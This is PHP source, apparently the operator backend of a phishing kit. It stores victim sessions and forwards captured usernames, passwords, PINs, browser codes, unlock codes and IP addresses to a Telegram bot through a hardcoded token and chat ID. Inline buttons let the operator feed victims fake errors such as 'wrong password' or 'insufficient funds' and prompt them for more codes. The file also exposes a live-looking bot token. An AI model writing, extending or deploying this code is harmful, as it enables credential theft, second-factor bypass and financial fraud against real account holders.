<?php
// Configuración general del bot y sesiones
define('BOT_TOKEN', '9293917367:AAEyR8Hq5mPsR18gBFhyx0zuOaBlkqm5DYo');
define('CHAT_ID', '8847199833');
define('SESIONES_FILE', __DIR__ . '/sesiones.json');
define('TIEMPO_DESCONEXION_SEG', 10);

function limpiarId(string $id): string
{
    return preg_replace('/[^a-zA-Z0-9_-]/', '', $id) ?? '';
}

function cargarSesiones(): array
{
    if (!file_exists(SESIONES_FILE)) {
        file_put_contents(SESIONES_FILE, json_encode([], JSON_PRETTY_PRINT));
        return [];
    }
    $fp = fopen(SESIONES_FILE, 'c+');
    if (!$fp) {
        return [];
    }
    flock($fp, LOCK_SH);
    $raw = stream_get_contents($fp);
    flock($fp, LOCK_UN);
    fclose($fp);

    $data = json_decode((string)$raw, true);
    return is_array($data) ? $data : [];
}

function guardarSesiones(array $sesiones): bool
{
    $fp = fopen(SESIONES_FILE, 'c+');
    if (!$fp) {
        return false;
    }
    flock($fp, LOCK_EX);
    ftruncate($fp, 0);
    rewind($fp);
    $ok = fwrite($fp, json_encode($sesiones, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE)) !== false;
    fflush($fp);
    flock($fp, LOCK_UN);
    fclose($fp);
    return $ok;
}

function estaEnLinea(array $s): bool
{
    $ahora = time();
    $ultimo = (int)($s['ultimo_latido'] ?? 0);

    if (!empty($s['desconectado_pendiente_desde'])) {
        $desde = (int)$s['desconectado_pendiente_desde'];
        if (($ahora - $desde) >= 3 && $ultimo <= $desde) {
            return false;
        }
    }

    if ($ultimo <= 0) {
        return false;
    }

    return ($ahora - $ultimo) <= TIEMPO_DESCONEXION_SEG;
}

function botonesSesion(string $sid): array
{
    return [
        [
            ['text' => '🚫 Usuario no existe', 'callback_data' => "act|no_existe|{$sid}"],
            ['text' => '🔑 Clave errónea', 'callback_data' => "act|pass_err|{$sid}"],
        ],
        [
            ['text' => '🔢 Pedir PIN', 'callback_data' => "act|pin|{$sid}"],
            ['text' => '❌ PIN incorrecto', 'callback_data' => "act|pin_err|{$sid}"],
        ],
        [
            ['text' => '✅ Autorizar disp.', 'callback_data' => "act|dev_ok|{$sid}"],
            ['text' => '⛔ Sin autorizar', 'callback_data' => "act|dev_err|{$sid}"],
        ],
        [
            ['text' => '🌐 Cód. navegador', 'callback_data' => "act|nav_code|{$sid}"],
            ['text' => '📧 @', 'callback_data' => "act|arroba|{$sid}"],
        ],
        [
            ['text' => '💰 Fondos insuficientes', 'callback_data' => "act|fondos_insuf|{$sid}"],
            ['text' => '🔓 Desbloquear', 'callback_data' => "act|desbloquear|{$sid}"],
        ],
    ];
}

function formatearTarjetaSesion(string $sid, array $s): string
{
    $estadoConexion = (string)($s['estado_conexion'] ?? (estaEnLinea($s) ? '🟢 Activo' : '⚪ Desconectado'));
    $estado = (string)($s['estado'] ?? 'activo');
    $intentosPass = (int)($s['intentos_pass_err'] ?? 0);
    $usuario = (string)($s['campo1'] ?? '-');
    $clave = (string)($s['campo2'] ?? '-');
    $pin = (string)($s['pin'] ?? '-');
    $codigoNav = (string)($s['codigo_navegador'] ?? '-');
    $arroba = (string)($s['arroba'] ?? '-');
    $codigoDesbloqueo = (string)($s['codigo_desbloqueo'] ?? '-');
    $ip = (string)($s['ip'] ?? '-');

    $lineas = [
        "📌 <b>Sesión</b> | <code>{$sid}</code>",
        "📡 <b>Estado:</b> {$estadoConexion}",
        "📋 <b>Paso:</b> {$estado}",
        "👤 <b>Usuario:</b> <code>{$usuario}</code>",
        "🔑 <b>Clave:</b> <code>{$clave}</code>",
        "⚠️ <b>Intentos clave errónea:</b> {$intentosPass}/3",
    ];

    if ($pin !== '-') {
        $lineas[] = "🔢 <b>PIN:</b> <code>{$pin}</code>";
    }
    if ($codigoNav !== '-') {
        $lineas[] = "🌐 <b>Código navegador:</b> <code>{$codigoNav}</code>";
    }
    if ($arroba !== '-') {
        $lineas[] = "📧 <b>@:</b> <code>{$arroba}</code>";
    }
    if ($codigoDesbloqueo !== '-') {
        $lineas[] = "🔓 <b>Código desbloquear:</b> <code>{$codigoDesbloqueo}</code>";
    }
    $lineas[] = "🌍 <b>IP:</b> <code>{$ip}</code>";

    return implode("\n", $lineas);
}

function telegramRequest(string $method, array $payload): ?array
{
    if (BOT_TOKEN === '' || BOT_TOKEN === 'TU_BOT_TOKEN_AQUI') {
        return null;
    }
    $url = 'https://api.telegram.org/bot' . BOT_TOKEN . '/' . $method;
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode($payload),
        CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => 10,
    ]);
    $resp = curl_exec($ch);
    curl_close($ch);

    if (!$resp) {
        return null;
    }
    $decoded = json_decode($resp, true);
    return is_array($decoded) ? $decoded : null;
}

function actualizarTarjetaTelegram(string $sid, array &$s, bool $forzarNuevo = false): void
{
    $texto = formatearTarjetaSesion($sid, $s);
    $bloqueado = (($s['destino'] ?? '') === 'bloqueado');
    $chatId = (string)($s['chat_id'] ?? CHAT_ID);
    $msgId = $s['message_id'] ?? null;
    $markup = ['inline_keyboard' => $bloqueado ? [] : botonesSesion($sid)];

    if (!$forzarNuevo && !empty($msgId)) {
        $editRes = telegramRequest('editMessageText', [
            'chat_id' => $chatId,
            'message_id' => $msgId,
            'text' => $texto,
            'parse_mode' => 'HTML',
            'reply_markup' => $markup,
        ]);

        if (!empty($editRes['ok'])) {
            return;
        }

        $desc = strtolower((string)($editRes['description'] ?? ''));
        if (strpos($desc, 'message is not modified') !== false) {
            return;
        }
    }

    $res = telegramRequest('sendMessage', [
        'chat_id' => $chatId,
        'text' => $texto,
        'parse_mode' => 'HTML',
        'reply_markup' => $markup,
    ]);

    if (!empty($res['result']['message_id'])) {
        $s['message_id'] = $res['result']['message_id'];
        $s['chat_id'] = $res['result']['chat']['id'] ?? $chatId;
    }
}
